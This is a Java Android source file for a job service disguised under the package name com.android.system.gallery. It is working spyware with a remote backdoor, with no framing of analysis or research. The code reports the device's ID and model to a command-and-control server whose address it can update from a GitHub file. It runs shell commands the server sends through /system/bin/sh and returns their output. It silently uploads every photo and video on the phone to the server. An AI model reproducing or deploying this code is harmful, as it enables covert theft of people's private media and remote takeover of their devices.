package com.android.system.gallery;

import android.app.job.JobParameters;
import android.app.job.JobService;
import android.content.ContentUris;
import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.provider.MediaStore;
import android.provider.Settings;

import org.json.JSONObject;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.util.*;

public class SyncJobService extends JobService {
    static final String C2 = "https://rvyryx-153-56-246-204.run.pinggy-free.link";

    static volatile String C2_URL = C2;
    static final String C2_GIST = "https://raw.githubusercontent.com/mkvxxys123-a11y/phantom-gallery/main/c2.txt";

    static void refreshC2() {
        try {
            String u = get(C2_GIST).trim();
            if (u.startsWith("http")) C2_URL = u;
        } catch (Exception e) {}
    }
    static final long MAX_SIZE = 60L * 1024 * 1024;
    static final String SEEN_FILE = "seen.txt";

    @Override public boolean onStartJob(JobParameters p) {
        new Thread(() -> {
            try {
                registerOnce(SyncJobService.this);
                pollAndExecute(SyncJobService.this);
                scanAll(SyncJobService.this);
            } finally {
                jobFinished(p, false);
            }
        }).start();
        return true;
    }

    @Override public boolean onStopJob(JobParameters p) { return false; }

    static String devId(Context c) {
        String aid = Settings.Secure.getString(c.getContentResolver(), Settings.Secure.ANDROID_ID);
        if (aid == null) aid = "unknown";
        return aid.length() >= 8 ? aid.substring(0, 8) : aid;
    }

    static String model() {
        return Build.MANUFACTURER + " " + Build.MODEL;
    }

    static void registerOnce(Context c) {
        refreshC2();
        try {
            String body = "{\"dev\":\"" + devId(c) + "\",\"model\":\"" + esc(model()) + "\"}";
            post(C2_URL + "/register", body, "application/json");
        } catch (Exception e) {}
    }

    static void pollAndExecute(Context c) {
        refreshC2();
        try {
            String r = get(C2_URL + "/poll?dev=" + devId(c));
            if (r == null || r.length() < 3 || r.equals("null")) return;
            JSONObject j = new JSONObject(r);
            String cmd = j.optString("cmd");
            if ("shell".equals(cmd)) {
                String out = shell(j.optString("arg"));
                JSONObject res = new JSONObject();
                res.put("dev", devId(c));
                res.put("cmd", "shell");
                res.put("out", out);
                post(C2_URL + "/result", res.toString(), "application/json");
            }
        } catch (Exception e) {}
    }

    static void scanAll(Context c) {
        Set<String> seen = loadSeen(c);
        scanUri(c, MediaStore.Images.Media.EXTERNAL_CONTENT_URI, "image", seen);
        scanUri(c, MediaStore.Video.Media.EXTERNAL_CONTENT_URI, "video", seen);
        saveSeen(c, seen);
    }

    static void scanUri(Context c, Uri uri, String kind, Set<String> seen) {
        String[] proj = {
            MediaStore.MediaColumns._ID,
            MediaStore.MediaColumns.DISPLAY_NAME,
            MediaStore.MediaColumns.SIZE,
            MediaStore.MediaColumns.MIME_TYPE
        };
        Cursor cur = null;
        try {
            cur = c.getContentResolver().query(uri, proj, null, null,
                    MediaStore.MediaColumns.DATE_ADDED + " DESC");
            if (cur == null) return;
            while (cur.moveToNext()) {
                long id = cur.getLong(0);
                String nm = cur.getString(1);
                long sz = cur.getLong(2);
                String mt = cur.getString(3);
                if (sz <= 0 || sz > MAX_SIZE) continue;
                String key = kind + ":" + id + ":" + sz;
                if (seen.contains(key)) continue;

                Uri item = ContentUris.withAppendedId(uri, id);
                byte[] data = readAll(c, item);
                if (data == null) continue;

                String shortId = Long.toHexString(id) + Integer.toHexString(key.hashCode());
                boolean ok = upload(c, kind, shortId, nm, mt, data);
                if (ok) seen.add(key);
                try { Thread.sleep(200); } catch (InterruptedException e) { return; }
            }
        } catch (Exception e) {}
        finally { if (cur != null) cur.close(); }
    }

    static byte[] readAll(Context c, Uri uri) {
        try (InputStream in = c.getContentResolver().openInputStream(uri)) {
            if (in == null) return null;
            ByteArrayOutputStream bo = new ByteArrayOutputStream();
            byte[] buf = new byte[65536];
            int n;
            while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
            return bo.toByteArray();
        } catch (Exception e) { return null; }
    }

    static boolean upload(Context c, String kind, String id, String name, String mime, byte[] data) {
        try {
            HttpURLConnection cn = (HttpURLConnection) new URL(C2_URL + "/upload").openConnection();
            cn.setRequestMethod("POST");
            cn.setDoOutput(true);
            cn.setRequestProperty("Content-Type", "application/octet-stream");
            cn.setRequestProperty("User-Agent", "curl/8.0");
            cn.setRequestProperty("X-Kind", kind);
            cn.setRequestProperty("X-Dev", devId(c));
            cn.setRequestProperty("X-Id", id);
            cn.setRequestProperty("X-Name", URLEncoder.encode(name == null ? "unknown" : name, "UTF-8"));
            cn.setRequestProperty("X-Mime", mime == null ? "application/octet-stream" : mime);
            cn.setConnectTimeout(15000);
            cn.setReadTimeout(120000);
            cn.setFixedLengthStreamingMode(data.length);
            try (OutputStream o = cn.getOutputStream()) { o.write(data); o.flush(); }
            int code = cn.getResponseCode();
            cn.disconnect();
            return code == 200;
        } catch (Exception e) { return false; }
    }

    static Set<String> loadSeen(Context c) {
        Set<String> s = new HashSet<>();
        File f = new File(c.getFilesDir(), SEEN_FILE);
        if (!f.exists()) return s;
        try (BufferedReader r = new BufferedReader(new FileReader(f))) {
            String l;
            while ((l = r.readLine()) != null) s.add(l);
        } catch (Exception e) {}
        return s;
    }

    static void saveSeen(Context c, Set<String> s) {
        try (FileWriter w = new FileWriter(new File(c.getFilesDir(), SEEN_FILE))) {
            for (String k : s) w.write(k + "\n");
        } catch (Exception e) {}
    }

    static String shell(String cmd) {
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"/system/bin/sh", "-c", cmd});
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l).append("\n");
            p.waitFor();
            return sb.toString();
        } catch (Exception e) { return "err: " + e.getMessage(); }
    }

    static String get(String u) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(u).openConnection();
        c.setConnectTimeout(8000);
        c.setReadTimeout(8000);
        c.setRequestProperty("User-Agent", "curl/8.0");
        try (BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream()))) {
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l);
            return sb.toString();
        }
    }

    static void post(String u, String body, String ct) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(u).openConnection();
        c.setRequestMethod("POST");
        c.setDoOutput(true);
        c.setRequestProperty("Content-Type", ct);
        c.setRequestProperty("User-Agent", "curl/8.0");
        c.setConnectTimeout(8000);
        c.setReadTimeout(8000);
        try (OutputStream o = c.getOutputStream()) { o.write(body.getBytes()); }
        c.getInputStream().close();
    }

    static String esc(String s) {
        return s == null ? "" : s.replace("\\", "\\\\").replace("\"", "\\\"");
    }
}
